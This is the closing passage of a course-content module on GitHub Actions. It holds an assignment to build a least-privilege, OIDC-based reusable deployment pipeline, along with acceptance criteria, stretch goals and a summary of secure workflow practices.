      explanation: "Composite actions have no `secrets` context; the calling job passes values via `with:` inputs or `env:`.",
    },
  ],
  assignment: {
    title: "Build an organisation-ready pipeline",
    brief: "Create a central repository containing a reusable build-and-deploy workflow and a composite setup action, then call them from an application repository with least-privilege permissions, OIDC (or a simulated deploy step) and a protected production environment.",
    requirements: [
      "A composite action that sets up the toolchain with caching",
      "A reusable workflow with typed inputs (environment, image) and an output (deployment URL)",
      "An application workflow that calls it for staging and then production",
      "Top-level `permissions: contents: read`; `id-token: write` only on deploy jobs",
      "A `production` environment with a required reviewer and branch rule `main`",
    ],
    acceptanceCriteria: [
      "A push to `main` deploys staging automatically and pauses for approval before production",
      "A branch other than `main` cannot deploy to production (show the blocked run)",
      "The workflow contains no long-lived cloud credentials",
      "Untrusted event data is only used through environment variables",
    ],
    stretchGoals: [
      "Customise the OIDC subject to include `job_workflow_ref` so only the central workflow can assume the role",
      "Add a `workflow_dispatch` rollback entry point that redeploys a chosen previous image digest",
    ],
  },
  summary: [
    "Workflows react to events; jobs run in parallel on separate runners; steps run sequentially.",
    "`needs`, outputs and status functions express the job graph and its conditions.",
    "Untrusted data must never be interpolated into scripts.",
    "Reusable workflows share jobs; composite actions share steps.",
    "Least-privilege tokens, OIDC and protected environments secure deployments.",
  ],
};

export default githubActions;
